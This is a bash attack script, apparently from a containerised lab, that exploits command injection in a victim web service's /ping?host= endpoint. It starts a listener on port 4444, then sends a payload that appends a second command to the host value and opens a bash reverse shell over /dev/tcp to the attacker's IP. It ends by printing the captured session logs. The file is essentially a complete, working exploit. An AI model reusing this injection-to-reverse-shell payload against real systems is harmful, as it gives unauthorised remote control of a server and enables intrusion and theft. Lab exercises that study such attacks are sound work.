#!/bin/bash
# Command injection -> reverse shell against the victim /ping endpoint
# (run inside attacker container)
set -u
TARGET="${TARGET:-http://172.28.0.10}"
ATTACKER_IP="${ATTACKER_IP:-172.28.0.20}"

mkdir -p /logs/attack
rm -f /logs/attack/revshell_session.log /logs/attack/listener.log

python3 /opt/attacker/revshell_listener.py 4444 > /logs/attack/listener.log 2>&1 &
LPID=$!
sleep 0.7

PAYLOAD="127.0.0.1; bash -c 'bash -i >& /dev/tcp/${ATTACKER_IP}/4444 0>&1' &"
echo "[*] Injecting via /ping?host= :"
echo "    $PAYLOAD"
curl -sS -G "$TARGET/ping" --data-urlencode "host=$PAYLOAD"; echo

wait "$LPID" || true
echo "===== listener log ====="
cat /logs/attack/listener.log
echo "===== reverse shell session ====="
cat /logs/attack/revshell_session.log 2>/dev/null || echo "(no session logged)"
